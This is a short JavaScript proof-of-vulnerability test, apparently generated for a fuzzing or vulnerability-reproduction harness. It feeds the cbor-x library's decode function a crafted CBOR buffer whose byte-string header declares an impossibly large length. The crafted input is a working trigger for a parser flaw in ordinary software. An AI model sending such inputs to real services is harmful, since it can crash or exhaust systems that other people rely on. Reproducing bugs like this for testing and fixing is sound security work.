'use strict';
// PoV — generated. Uses the shared NPM harness (ttt/npm/pov-runner.js) located by walking up.
const path = require('path'), fs = require('fs');
function findRunner(d) { while (d !== path.dirname(d)) { const p = path.join(d, 'ttt', 'npm', 'pov-runner.js'); if (fs.existsSync(p)) return p; d = path.dirname(d); } throw new Error('ttt/npm/pov-runner.js not found'); }
const { run } = require(findRunner(__dirname));
const { decode } = require('cbor-x');

const generate = d => { void d; return Buffer.from([0x7b, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x61]); };
function consume(data) { decode(data); }

run({ generate, consume });
